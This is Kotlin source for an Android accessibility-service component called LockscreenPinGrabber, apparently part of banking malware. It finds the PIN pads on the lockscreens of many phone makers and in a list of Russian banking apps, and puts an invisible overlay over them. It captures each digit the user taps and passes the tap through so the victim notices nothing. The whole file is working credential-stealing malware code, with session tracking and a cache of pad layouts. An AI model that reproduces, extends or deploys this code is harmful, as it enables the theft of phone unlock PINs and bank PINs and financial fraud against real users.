package team159.cc.pin

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.KeyguardManager
import android.content.Context
import android.graphics.Path
import android.graphics.PixelFormat
import android.graphics.Rect
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.Looper
import android.os.SystemClock
import android.util.Log
import android.view.Gravity
import android.view.MotionEvent
import android.view.WindowManager
import android.view.accessibility.AccessibilityNodeInfo
import android.widget.FrameLayout
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Overlay-based lockscreen PIN grabber — ONE window over the union-rect of digit buttons.
 *
 * Digit taps: ACTION_CLICK on accessibility node from background thread (no window mutation).
 * Non-digit taps (delete, emergency, confirm inside union): removeView → gesture → re-add.
 * This avoids the "dropping inconsistent event" bug that hit-based multi-window approaches suffer.
 */
class LockscreenPinGrabber {

    companion object {
        private const val TAG = "LockPinGrabber"

        private val LOCKSCREEN_PACKAGES = setOf(
            "com.android.systemui",
            "com.android.keyguard",
            "com.miui.keyguard",
            "com.miui.aod",
            "com.miui.securitycenter",
            "com.samsung.android.systemui",
            "com.samsung.android.app.aodservice",
            "com.huawei.android.launcher",
            "com.huawei.systemmanager",
            "com.oppo.lockscreen",
            "com.coloros.lockscreen",
            "com.realme.keyguard",
            "com.oneplus.security",
            "com.vivo.keyguard",
        )

        // Bank and crypto apps that suppress TYPE_VIEW_CLICKED — captured via overlay only.
        private val BANK_PACKAGES = setOf(
            "ru.sberbankmobile",
            "com.sberbank.android",
            "ru.vtb24.mobilebanking.android",
            "ru.alfabank.mobile.android",
            "com.idamob.tinkoff.android",
            "com.akbars.mobile",
            "ru.gazprombank.android",
            "ru.raiffeisennews.ru",
            "ru.mts.mtsbank",
            "ru.rosbank.android",
            "ru.otkritie.mobile",
        )

        val MONITORED_PACKAGES: Set<String> = LOCKSCREEN_PACKAGES + BANK_PACKAGES

        /**
         * Системные диалоги поверх текущего приложения (permission controller,
         * package installer, VPN consent) — НЕ разрывают сессию сбора.
         */
        private val TRANSIENT_PKGS = setOf(
            "android",
            "com.android.permissioncontroller",
            "com.google.android.permissioncontroller",
            "com.android.packageinstaller",
            "com.android.vpndialogs",
        )

        /** Экранные клавиатуры: цифровой ряд — не пин-пад, никогда не активируемся. */
        private val IME_PKGS = setOf(
            "com.google.android.inputmethod.latin",
            "com.touchtype.swiftkey",
            "com.samsung.android.honeyboard",
            "ru.yandex.androidkeyboard",
            "com.baidu.input",
        )

        /** Лаунчеры, браузеры и системный поиск — не сканируем дерево и не ставим пин-оверлей. */
        private val SKIP_SCAN_PKGS = setOf(
            "com.google.android.apps.nexuslauncher",
            "com.android.launcher",
            "com.android.launcher3",
            "com.miui.home",
            "com.sec.android.app.launcher",
            "com.huawei.android.launcher",
            "com.oppo.launcher",
            "com.bbk.launcher2",
            "com.google.android.googlequicksearchbox",
            "com.android.chrome",
            "org.mozilla.firefox",
            "com.opera.browser",
            "com.yandex.browser",
            "com.sec.android.app.sbrowser",
            "com.android.vending",
        )

        private val KEY_ID_TEMPLATES = listOf(
            "com.android.systemui:id/key%d",
            "com.android.keyguard:id/key%d",
            "com.samsung.android.systemui:id/key%d",
            "com.miui.keyguard:id/key%d",
            "com.miui.aod:id/key%d",
            "com.vivo.keyguard:id/key%d",
            "com.oppo.lockscreen:id/key%d",
            "com.coloros.lockscreen:id/key%d",
            "com.realme.keyguard:id/key%d",
            "com.oneplus.security:id/key%d",
        )

        private const val PREFS             = "pin_grabber_cache"
        private const val SCAN_FAST_MS      = 120L
        private const val SCAN_STABLE_MS    = 700L
        private const val HIDE_DELAY_MS     = 800L
        private const val TOUCH_RESTORE_MS  = 40L
        private const val GESTURE_SAFETY_MS = 300L
        private const val HIDE_RECHECK_MS   = 2_500L
        private const val MIN_BUTTONS       = 9
        private const val MIN_DISTINCT      = 9
        private const val IDLE_SCAN_LIMIT   = 25
        private const val REBUILD_TOLERANCE = 20
        private const val STALE_SCAN_LIMIT  = 12
    }

    private var service: AccessibilityService? = null
    private var windowManager: WindowManager? = null
    private val mainHandler = Handler(Looper.getMainLooper())
    private var scanThread: HandlerThread? = null
    private var scanHandler: Handler? = null

    private var scanRunnable: Runnable? = null
    private var hideRunnable: Runnable? = null
    @Volatile private var isScanning    = false
    @Volatile private var padConfirmed  = false
    private var emptyScanStreak         = 0
    private var lastDigitAt             = 0L
    private var lastDigitValue          = ""
    private var screenWidth             = 0
    private var screenHeight            = 0
    private var digitCallback: ((String) -> Unit)? = null
    private var sessionEndCallback: (() -> Unit)?  = null
    private var currentPkg              = ""
    private var needsKeyguardCheck      = false

    private var shownButtons: List<Pair<Rect, String>>? = null
    /** Single overlay window; non-null iff overlay is live (may be temporarily absent during gesture). */
    private var padView: PadView? = null

    fun attach(service: AccessibilityService, onDigit: (String) -> Unit, onSessionEnd: (() -> Unit)? = null) {
        this.service            = service
        this.digitCallback      = onDigit
        this.sessionEndCallback = onSessionEnd
        this.windowManager      = service.getSystemService(Context.WINDOW_SERVICE) as? WindowManager
        val m = service.resources.displayMetrics
        screenWidth  = m.widthPixels
        screenHeight = m.heightPixels
        if (scanThread == null) {
            val t = HandlerThread("pin-scan")
            t.start()
            scanThread  = t
            scanHandler = Handler(t.looper)
        }
    }

    fun detach() {
        isScanning = false
        stopScan()
        cancelHide()
        mainHandler.removeCallbacksAndMessages(null)
        // Снимаем оверлей ПОСЛЕ очистки очереди — иначе запощенный removeOverlay
        // был бы отменён removeCallbacksAndMessages и окно осталось бы на экране.
        if (Looper.myLooper() == Looper.getMainLooper()) {
            removeOverlay()
        } else {
            val wm = windowManager
            val view = padView
            mainHandler.post {
                view?.let { v -> try { wm?.removeView(v) } catch (_: Exception) {} }
                padView = null
            }
        }
        scanHandler?.removeCallbacksAndMessages(null)
        scanThread?.quitSafely()
        scanThread   = null
        scanHandler  = null
        shownButtons = null
        service      = null
        windowManager = null
        digitCallback = null
        sessionEndCallback = null
    }

    fun onForegroundShown(pkg: String) {
        if (pkg.isBlank()) return
        if (pkg in TRANSIENT_PKGS || pkg in IME_PKGS || pkg == service?.packageName) {
            // Системный диалог, клавиатура или собственный оверлей — сессию не рвём.
            Log.d(TAG, "transient/IME/own window pkg=$pkg — session kept ($currentPkg)")
            return
        }
        if (pkg in SKIP_SCAN_PKGS) {
            cancelHide()
            if (isScanning) {
                Log.i(TAG, "foreground switch $currentPkg -> $pkg (skipped pkg), ending previous session")
                commitHidden()
            }
            return
        }

        // Only monitor lockscreen and bank packages — end any active session but don't start a new one.
        if (pkg !in MONITORED_PACKAGES) {
            cancelHide()
            if (isScanning) {
                Log.i(TAG, "foreground switch $currentPkg -> $pkg (unmonitored), ending previous session")
                commitHidden()
            }
            return
        }

        cancelHide()
        if (isScanning && currentPkg == pkg) {
            scheduleScan(0L)  // re-arm scanner if it went idle (IDLE_SCAN_LIMIT reached)
            return
        }
        if (isScanning) {
            Log.i(TAG, "foreground switch $currentPkg -> $pkg, ending previous session")
            commitHidden()
        }
        val svc = service ?: return

        needsKeyguardCheck = pkg in LOCKSCREEN_PACKAGES
        currentPkg = pkg

        if (needsKeyguardCheck) {
            val km = svc.getSystemService(KeyguardManager::class.java)
            if (km?.isKeyguardLocked != true) {
                mainHandler.postDelayed({
                    if (!isScanning) {
                        val km2 = service?.getSystemService(KeyguardManager::class.java)
                        if (km2?.isKeyguardLocked == true) onForegroundShown(pkg)
                    }
                }, 400L)
                return
            }
        }

        Log.i(TAG, "capture session started: $pkg (keyguard=$needsKeyguardCheck)")
        isScanning      = true
        padConfirmed    = false
        emptyScanStreak = 0
        scanCount       = 0

        loadCachedLayout()?.let { cached ->
            mainHandler.post {
                if (isScanning && padView == null) {
                    rebuildOverlay(cached)
                    Log.i(TAG, "overlay from cache: ${cached.size} buttons")
                }
            }
        }
        scheduleScan(0L)
    }

    /** Пакет приложения, чья сессия сбора сейчас активна. */
    fun sessionPackage(): String = currentPkg

    /**
     * TYPE_WINDOW_CONTENT_CHANGED из активного приложения: пин-пад мог
     * появиться без смены окна (навигация внутри приложения). Будим сканер.
     */
    fun onContentChanged(pkg: String) {
        if (!isScanning || pkg != currentPkg || padConfirmed) return
        emptyScanStreak = 0
        scheduleScan(SCAN_FAST_MS)
    }

    fun onForegroundHidden() {
        if (!isScanning) return

        // Lockscreen-specific: system sends TYPE_WINDOW_STATE_CHANGED for every transient
        // event (PIN field focus, keyboard, notifications) while keyguard is still locked.
        // Don't flicker the overlay — keep it up and schedule a single periodic recheck.
        if (needsKeyguardCheck) {
            val km = service?.getSystemService(KeyguardManager::class.java)
            if (km?.isKeyguardLocked == true) {
                Log.d(TAG, "hidden skipped — keyguard still locked")
                if (hideRunnable == null) {
                    val recheck = Runnable {
                        hideRunnable = null
                        if (!isScanning) return@Runnable
                        val km2 = service?.getSystemService(KeyguardManager::class.java)
                        if (km2?.isKeyguardLocked == false) commitHidden()
                    }
                    hideRunnable = recheck
                    mainHandler.postDelayed(recheck, HIDE_RECHECK_MS)
                }
                return
            }
        }

        cancelHide()
        removeOverlay()
        shownButtons = null
        val r = Runnable { commitHidden() }
        hideRunnable = r
        mainHandler.postDelayed(r, HIDE_DELAY_MS)
    }

    private fun commitHidden() {
        if (isScanning) Log.i(TAG, "capture session ended: $currentPkg")
        isScanning = false
        stopScan()
        removeOverlay()
        shownButtons = null
        sessionEndCallback?.invoke()
    }

    private fun cancelHide() {
        hideRunnable?.let { mainHandler.removeCallbacks(it) }
        hideRunnable = null
    }

    private fun scheduleScan(delayMs: Long) {
        if (!isScanning) return
        val h = scanHandler ?: return
        scanRunnable?.let { h.removeCallbacks(it) }
        val r = Runnable { scanAndBuild() }
        scanRunnable = r
        h.postDelayed(r, delayMs)
    }

    private fun stopScan() {
        scanRunnable?.let { scanHandler?.removeCallbacks(it) }
        scanRunnable = null
    }

    // ── Layout cache ──────────────────────────────────────────────────────────

    private fun cacheKey() = "layout_v2_${screenWidth}x${screenHeight}_${currentPkg.replace('.', '_')}"

    private fun loadCachedLayout(): List<Pair<Rect, String>>? {
        val svc = service ?: return null
        val raw = try {
            val ctx = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N)
                svc.createDeviceProtectedStorageContext() else svc
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(cacheKey(), null)
        } catch (_: Throwable) { null } ?: return null
        val out = mutableListOf<Pair<Rect, String>>()
        try {
            for (entry in raw.split(";")) {
                val (digit, rectStr) = entry.split(":", limit = 2)
                val (l, t, r, b) = rectStr.split(",").map { it.toInt() }
                val rect = Rect(l, t, r, b)
                if (!rect.isEmpty) out.add(rect to digit)
            }
        } catch (_: Throwable) { return null }
        return out.takeIf { it.size >= MIN_BUTTONS }
    }

    private fun saveCachedLayout(buttons: List<Pair<Rect, String>>) {
        if (buttons.size < MIN_BUTTONS) return
        val svc = service ?: return
        val raw = buttons.joinToString(";") { (rect, digit) ->
            "$digit:${rect.left},${rect.top},${rect.right},${rect.bottom}"
        }
        try {
            val ctx = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N)
                svc.createDeviceProtectedStorageContext() else svc
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                .edit().putString(cacheKey(), raw).apply()
        } catch (_: Throwable) {}
    }

    // ── Scanning (background thread) ──────────────────────────────────────────

    private fun scanAndBuild() {
        if (!isScanning) return
        val svc  = service ?: run { scheduleScan(SCAN_FAST_MS); return }
        val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null }
        if (root == null) { scheduleScan(SCAN_FAST_MS); return }

        val buttons = mutableListOf<Pair<Rect, String>>()
        try { collectPinButtons(root, buttons) } finally { try { root.recycle() } catch (_: Throwable) {} }

        val distinctDigits = buttons.map { it.second }.toSet().size
        val padFound = buttons.size >= MIN_BUTTONS && distinctDigits >= MIN_DISTINCT

        if (padFound) {
            if (!padConfirmed) {
                Log.i(TAG, "pin-pad detected pkg=$currentPkg buttons=${buttons.size} distinct=$distinctDigits")
            }
            emptyScanStreak = 0
            padConfirmed    = true
            val snap = buttons.toList()
            mainHandler.post {
                if (!isScanning) return@post
                if (needsRebuild(snap)) {
                    rebuildOverlay(snap)
                    Log.i(TAG, "overlay rebuilt: ${snap.size} buttons")
                }
                if (needsRebuildForCache(snap)) saveCachedLayout(snap)
            }
        } else {
            emptyScanStreak++
            scanCount++
            // Диагностика каждые ~5 сканов: видно, нашлись ли цифры вообще
            // и сколько кликабельных нод в дереве (банк vs локскрин).
            if (emptyScanStreak % 5 == 1) {
                Log.d(TAG, "scan#$scanCount pkg=$currentPkg buttons=${buttons.size} " +
                    "distinct=$distinctDigits clickableNodes=$lastScanClickable digitNodes=$lastScanDigitNodes " +
                    "digits=${buttons.map { it.second }.toSet().sorted().joinToString("")}")
            }
            if (padConfirmed && shownButtons != null) {
                Log.i(TAG, "pin-pad lost pkg=$currentPkg (buttons=${buttons.size})")
                padConfirmed = false
                mainHandler.post {
                    removeOverlay(); shownButtons = null
                    // Bank PIN: pad disappeared after entry — end session now so the PIN fires
                    // immediately, not when the user leaves the app.
                    // Lockscreen (needsKeyguardCheck) keeps the session alive across transient hides.
                    if (!needsKeyguardCheck) commitHidden()
                }
            } else if (!padConfirmed && shownButtons != null && emptyScanStreak >= STALE_SCAN_LIMIT) {
                mainHandler.post { removeOverlay(); shownButtons = null }
            }
            // Generic-режим: пин-пада нет — не крутим сканер вечно, ждём
            // TYPE_WINDOW_CONTENT_CHANGED (onContentChanged поднимет снова).
            if (!needsKeyguardCheck && shownButtons == null && emptyScanStreak >= IDLE_SCAN_LIMIT) {
                Log.d(TAG, "no pin-pad after $emptyScanStreak scans pkg=$currentPkg — idle")
                return
            }
        }
        scheduleScan(if (padFound) SCAN_STABLE_MS else SCAN_FAST_MS)
    }

    private fun needsRebuild(new: List<Pair<Rect, String>>): Boolean {
        val old = shownButtons ?: return true
        if (old.size != new.size) return true
        val oldMap = old.associate { it.second to it.first }
        for ((rect, digit) in new) {
            val o = oldMap[digit] ?: return true
            if (Math.abs(o.left   - rect.left)   > REBUILD_TOLERANCE ||
                Math.abs(o.top    - rect.top)     > REBUILD_TOLERANCE ||
                Math.abs(o.right  - rect.right)   > REBUILD_TOLERANCE ||
                Math.abs(o.bottom - rect.bottom)  > REBUILD_TOLERANCE) return true
        }
        return false
    }

    private fun needsRebuildForCache(new: List<Pair<Rect, String>>): Boolean {
        val cached = loadCachedLayout() ?: return true
        if (cached.size != new.size) return true
        val cMap = cached.associate { it.second to it.first }
        for ((rect, digit) in new) {
            val o = cMap[digit] ?: return true
            if (Math.abs(o.left   - rect.left)   > REBUILD_TOLERANCE ||
                Math.abs(o.top    - rect.top)     > REBUILD_TOLERANCE ||
                Math.abs(o.right  - rect.right)   > REBUILD_TOLERANCE ||
                Math.abs(o.bottom - rect.bottom)  > REBUILD_TOLERANCE) return true
        }
        return false
    }

    private var scanCount             = 0
    @Volatile private var lastScanClickable  = 0
    @Volatile private var lastScanDigitNodes = 0

    private fun collectPinButtons(root: AccessibilityNodeInfo, out: MutableList<Pair<Rect, String>>) {
        lastScanClickable = 0
        lastScanDigitNodes = 0
        val seen = mutableSetOf<Rect>()
        for (digit in 0..9) {
            for (tpl in KEY_ID_TEMPLATES) {
                val id = String.format(tpl, digit)
                val nodes = try { root.findAccessibilityNodeInfosByViewId(id) } catch (_: Throwable) { emptyList() }
                for (node in nodes) {
                    try {
                        if (node.isVisibleToUser) {
                            val b = Rect(); node.getBoundsInScreen(b)
                            if (!b.isEmpty && seen.add(Rect(b))) out.add(Rect(b) to digit.toString())
                        }
                    } finally { try { node.recycle() } catch (_: Throwable) {} }
                }
            }
        }
        if (out.size >= MIN_BUTTONS) return
        // Проход 1: классика — кликабельные ноды с цифрой (локскрины OEM).
        walkForDigits(root, out, seen, 0, clickableOnly = true)
        if (out.size < MIN_BUTTONS) {
            // Проход 2 (банки): Compose/кастомные вью — цифра в некликабельной
            // ноде или в ребёнке кликабельного контейнера. Оверлей форвардит
            // тапы по координатам, поэтому clickability не обязательна.
            Log.d(TAG, "clickable pass found ${out.size}, trying relaxed pass pkg=$currentPkg")
            walkForDigits(root, out, seen, 0, clickableOnly = false)
        }
    }

    private fun walkForDigits(
        node: AccessibilityNodeInfo?,
        out: MutableList<Pair<Rect, String>>,
        seen: MutableSet<Rect>,
        depth: Int,
        clickableOnly: Boolean,
    ) {
        if (node == null || depth > 12) return
        try {
            if (node.isVisibleToUser) {
                if (node.isClickable) lastScanClickable++
                if (!clickableOnly || node.isClickable) {
                    val b = Rect(); node.getBoundsInScreen(b)
                    val label = singleDigit(node.text?.toString())
                        ?: singleDigit(node.contentDescription?.toString())
                        ?: digitFromDescendants(node)
                    if (label != null) {
                        lastScanDigitNodes++
                        if (isReasonableBounds(b) && seen.add(Rect(b))) {
                            out.add(Rect(b) to label)
                        } else {
                            Log.d(TAG, "digit '$label' rejected by bounds=$b pkg=$currentPkg")
                        }
                    }
                }
            }
            for (i in 0 until node.childCount) {
                val child = node.getChild(i) ?: continue
                try { walkForDigits(child, out, seen, depth + 1, clickableOnly) } finally { try { child.recycle() } catch (_: Throwable) {} }
            }
        } catch (_: Throwable) {}
    }

    /** Цифра в прямых потомках (до 2 уровней) — кликабельный контейнер с TextView внутри. */
    private fun digitFromDescendants(node: AccessibilityNodeInfo): String? {
        val found = mutableSetOf<String>()
        for (i in 0 until node.childCount.coerceAtMost(12)) {
            val c = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            try {
                var d = singleDigit(c.text?.toString())
                    ?: singleDigit(c.contentDescription?.toString())
                if (d == null) {
                    for (j in 0 until c.childCount.coerceAtMost(8)) {
                        val g = try { c.getChild(j) } catch (_: Throwable) { null } ?: continue
                        try {
                            val gd = singleDigit(g.text?.toString())
                                ?: singleDigit(g.contentDescription?.toString())
                            if (gd != null) d = gd
                        } finally { try { g.recycle() } catch (_: Throwable) {} }
                    }
                }
                if (d != null) found.add(d)
                if (found.size > 1) return null  // неоднозначно — контейнер целой строки
            } finally {
                try { c.recycle() } catch (_: Throwable) {}
            }
        }
        return found.singleOrNull()
    }

    // Accepts "7", "2абвг", "2 абвг", "0 +" — first char digit, short label (<= 6 chars), no extra digits.
    private fun singleDigit(raw: String?): String? {
        val v = raw?.trim() ?: return null
        if (v.isEmpty() || v.length > 6 || v[0] !in '0'..'9') return null
        for (i in 1 until v.length) {
            val ch = v[i]
            if (ch.isDigit()) return null
            if (!ch.isLetter() && !ch.isWhitespace() && ch != '+') return null
        }
        return v[0].toString()
    }

    private fun isReasonableBounds(b: Rect): Boolean {
        if (b.isEmpty) return false
        val w = b.width(); val h = b.height()
        val minW = if (screenWidth  > 0) (screenWidth  * 0.06f).toInt() else 30
        val maxW = if (screenWidth  > 0) (screenWidth  * 0.50f).toInt() else 600
        val minH = if (screenHeight > 0) (screenHeight * 0.03f).toInt() else 30
        val maxH = if (screenHeight > 0) (screenHeight * 0.18f).toInt() else 400
        return w in minW..maxW && h in minH..maxH
    }

    // ── Overlay: ONE window over union-rect, hit-test inside ─────────────────

    private fun rebuildOverlay(buttons: List<Pair<Rect, String>>) {
        removeOverlay()
        val svc = service ?: return
        val wm  = windowManager ?: return

        val union = Rect(buttons.first().first)
        buttons.forEach { union.union(it.first) }

        val params = WindowManager.LayoutParams(
            union.width(), union.height(),
            WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                    WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
            PixelFormat.TRANSLUCENT
        ).apply {
            gravity = Gravity.TOP or Gravity.START
            x = union.left
            y = union.top
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                layoutInDisplayCutoutMode =
                    WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
            }
        }

        val view = PadView(svc, union, buttons, params)
        try {
            wm.addView(view, params)
            padView = view
            shownButtons = buttons
        } catch (e: Exception) {
            Log.w(TAG, "addView failed: ${e.message}")
        }
    }

    private fun removeOverlay() {
        padView?.let { v ->
            try { windowManager?.removeView(v) } catch (_: Exception) {}
        }
        padView = null
    }

    /**
     * Single transparent window over the union-rect of all digit buttons.
     *
     * ACTION_DOWN hit-test:
     *   digit hit  → fire callback + ACTION_CLICK on node from bg thread (no window mutation)
     *   no digit   → ACTION_CLICK on node, fallback to removeView + dispatchGesture + re-addView
     */
    private inner class PadView(
        svc: AccessibilityService,
        private val origin: Rect,
        private val digits: List<Pair<Rect, String>>,
        private val params: WindowManager.LayoutParams,
    ) : FrameLayout(svc) {

        private val forwarding = AtomicBoolean(false)

        init { setBackgroundColor(android.graphics.Color.TRANSPARENT) }

        override fun onTouchEvent(ev: MotionEvent): Boolean {
            if (ev.action != MotionEvent.ACTION_DOWN) return true
            val sx = ev.rawX.toInt()
            val sy = ev.rawY.toInt()
            if (forwarding.get()) return true

            val hit = digits.firstOrNull { it.first.contains(sx, sy) }
            if (hit == null) {
                forwardRawTap(sx, sy)
                return true
            }

            val now = SystemClock.uptimeMillis()
            if (hit.second == lastDigitValue && now - lastDigitAt < 30L) return true
            lastDigitAt    = now
            lastDigitValue = hit.second

            Log.d(TAG, "captured digit=${hit.second}")
            try { digitCallback?.invoke(hit.second) } catch (_: Throwable) {}
            forwardDigitTap(hit.first)
            return true
        }

        /**
         * Digit tap: ACTION_CLICK on node from bg thread — no window removal needed.
         * Falls back to gesture (removeView → gesture → re-addView) only if ACTION_CLICK fails.
         */
        private fun forwardDigitTap(rect: Rect) {
            val h = scanHandler
            if (h == null) {
                mainHandler.post { dispatchWithRemove(rect.centerX().toFloat(), rect.centerY().toFloat()) {} }
                return
            }
            h.post {
                val svc = service
                var clicked = false
                if (svc != null) {
                    val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null }
                    if (root != null) {
                        try {
                            val node = findNodeByBounds(root, rect)
                            clicked = try { node?.performAction(AccessibilityNodeInfo.ACTION_CLICK) == true }
                                      catch (_: Throwable) { false }
                            try { node?.recycle() } catch (_: Throwable) {}
                        } finally {
                            try { root.recycle() } catch (_: Throwable) {}
                        }
                    }
                }
                if (!clicked) {
                    val cx = rect.centerX().toFloat()
                    val cy = rect.centerY().toFloat()
                    mainHandler.post { dispatchWithRemove(cx, cy) {} }
                }
            }
        }

        /**
         * Non-digit tap inside union-rect (delete, emergency, confirm):
         * сначала ACTION_CLICK на ноде под точкой — без удаления окна.
         * Жест (removeView → gesture → re-add) — только как запасной путь.
         */
        private fun forwardRawTap(sx: Int, sy: Int) {
            val h = scanHandler
            if (h == null) {
                mainHandler.post { dispatchWithRemove(sx.toFloat(), sy.toFloat()) {} }
                return
            }
            h.post {
                val clicked = clickNodeAt(sx, sy)
                if (!clicked) {
                    mainHandler.post { dispatchWithRemove(sx.toFloat(), sy.toFloat()) {} }
                }
            }
        }

        /** ACTION_CLICK по самой глубокой кликабельной ноде, содержащей точку. */
        private fun clickNodeAt(sx: Int, sy: Int): Boolean {
            val svc = service ?: return false
            val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null } ?: return false
            return try {
                val node = findClickableAtPoint(root, sx, sy)
                val ok = try { node?.performAction(AccessibilityNodeInfo.ACTION_CLICK) == true }
                         catch (_: Throwable) { false }
                try { node?.recycle() } catch (_: Throwable) {}
                ok
            } finally {
                try { root.recycle() } catch (_: Throwable) {}
            }
        }

        private fun findClickableAtPoint(
            node: AccessibilityNodeInfo,
            x: Int,
            y: Int,
            depth: Int = 0,
        ): AccessibilityNodeInfo? {
            if (depth > 12) return null
            var best: AccessibilityNodeInfo? = null
            try {
                val b = Rect()
                node.getBoundsInScreen(b)
                if (node.isVisibleToUser && node.isClickable && b.contains(x, y)) {
                    best = AccessibilityNodeInfo.obtain(node)
                }
                for (i in 0 until node.childCount) {
                    val child = node.getChild(i) ?: continue
                    val deeper = findClickableAtPoint(child, x, y, depth + 1)
                    if (deeper != null) {
                        if (best != null && deeper !== best) {
                            try { best.recycle() } catch (_: Throwable) {}
                        }
                        best = deeper
                    }
                    try { child.recycle() } catch (_: Throwable) {}
                }
            } catch (_: Throwable) {}
            return best
        }

        /**
         * Remove window, dispatch gesture, then re-add window.
         * Mutating window flags mid-event causes InputDispatcher to drop the event —
         * a full removeView/addView cycle avoids that.
         */
        private fun dispatchWithRemove(x: Float, y: Float, done: () -> Unit) {
            if (!forwarding.compareAndSet(false, true)) { done(); return }
            val finish: () -> Unit = {
                forwarding.set(false)
                done()
            }
            val wm  = windowManager ?: run { finish(); return }
            val svc = service       ?: run { finish(); return }
            if (padView !== this) { finish(); return }

            try { wm.removeView(this) } catch (_: Throwable) {}

            val restored = AtomicBoolean(false)
            val restore: () -> Unit = {
                if (restored.compareAndSet(false, true)) {
                    mainHandler.postDelayed({
                        if (padView === this@PadView && this@PadView.parent == null) {
                            try { wm.addView(this@PadView, params) } catch (_: Throwable) {}
                        }
                        finish()
                    }, TOUCH_RESTORE_MS)
                }
            }

            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) {
                restore(); return
            }
            val path    = Path().apply { moveTo(x, y) }
            val stroke  = GestureDescription.StrokeDescription(path, 0, 60)
            val gesture = GestureDescription.Builder().addStroke(stroke).build()
            var dispatched = false
            try {
                dispatched = svc.dispatchGesture(
                    gesture,
                    object : AccessibilityService.GestureResultCallback() {
                        override fun onCompleted(g: GestureDescription?) { restore() }
                        override fun onCancelled(g: GestureDescription?) { restore() }
                    },
                    null
                )
            } catch (_: Throwable) {}
            if (!dispatched) restore()
            // Safety-net: callback never fired (OEM bug) — restore window anyway.
            mainHandler.postDelayed({ restore() }, GESTURE_SAFETY_MS)
        }

        private fun findNodeByBounds(node: AccessibilityNodeInfo, target: Rect, depth: Int = 0): AccessibilityNodeInfo? {
            if (depth > 10) return null
            try {
                val b = Rect(); node.getBoundsInScreen(b)
                if (b == target && node.isClickable) return AccessibilityNodeInfo.obtain(node)
                for (i in 0 until node.childCount) {
                    val child = node.getChild(i) ?: continue
                    val result = findNodeByBounds(child, target, depth + 1)
                    if (result != null) {
                        if (result !== child) try { child.recycle() } catch (_: Throwable) {}
                        return result
                    }
                    try { child.recycle() } catch (_: Throwable) {}
                }
            } catch (_: Throwable) {}
            return null
        }
    }
}
